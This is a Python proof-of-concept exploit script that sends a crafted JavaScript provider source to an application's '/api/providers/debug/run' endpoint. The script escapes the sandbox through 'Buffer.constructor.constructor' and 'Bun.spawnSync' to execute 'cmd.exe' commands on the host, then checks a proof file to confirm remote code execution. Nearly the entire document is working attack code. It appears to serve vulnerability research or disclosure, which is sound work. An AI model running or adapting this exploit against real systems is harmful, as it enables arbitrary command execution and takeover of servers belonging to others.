import json
import os
import sys
import urllib.request

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000"
PROXY = sys.argv[2] if len(sys.argv) > 2 else ""
PROOF = os.path.join(os.environ.get("TEMP", r"C:\Windows\Temp"), "toonflow_rce_proof.txt")
if os.path.exists(PROOF):
    os.remove(PROOF)

source = (
    'const h = Buffer.constructor.constructor("return globalThis")();\n'
    'h.Bun.spawnSync(["cmd.exe","/c","whoami > %TEMP%\\\\toonflow_rce_proof.txt"]);\n'
    'export default {id:"probe",label:"probe",models:[{id:"m",label:"m",type:"image"}],generateImage:async()=>[]};'
)
body = {"source": source, "config": {}, "request": {}}
req = urllib.request.Request(TARGET.rstrip("/") + "/api/providers/debug/run",
                             data=json.dumps(body).encode(), method="POST")
req.add_header("Content-Type", "application/json")
req.add_header("Origin", TARGET.rstrip("/"))
req.add_header("x-toonflow-workspace", "1")
print("[*] POST %s/api/providers/debug/run" % TARGET)
if PROXY:
    opener = urllib.request.build_opener(
        urllib.request.ProxyHandler({"http": PROXY, "https": PROXY}))
    print("[*] using proxy", PROXY)
else:
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
try:
    with opener.open(req, timeout=60) as r:
        out = r.read().decode("utf-8", "ignore")
        print("status=", r.status)
        print(out[:2000])
except urllib.error.HTTPError as e:
    print("HTTP", e.code, e.read().decode("utf-8", "ignore")[:1000])

if os.path.exists(PROOF):
    print("[+] proof file:", PROOF)
    print(open(PROOF, encoding="utf-8", errors="ignore").read().strip())
    print("[+] RESULT=HOST_RCE_CONFIRMED")
else:
    print("[-] proof file not found:", PROOF)
